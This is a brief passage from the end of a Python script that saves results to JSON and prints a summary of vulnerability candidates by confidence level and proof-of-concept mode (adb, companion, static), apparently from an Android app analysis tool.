        json.dump(out, open(args.json, 'w'), indent=2)
    lo = sum(1 for c in candidates if c['confidence'] == 'low')
    print(f"candidates: {len(candidates)}  (high={hi} medium={len(candidates)-hi-lo} low={lo} | "
          f"adb={out['modes']['adb']} companion={out['modes']['companion']} static={out['modes']['static']})")
    for c in candidates:
        print(f"  {c['id']} [{c['confidence']:<6}][{c['poc_mode']:<9}] {c['class_id']:<24} {c['sink_refs'][0]}")


if __name__ == '__main__':
    main()
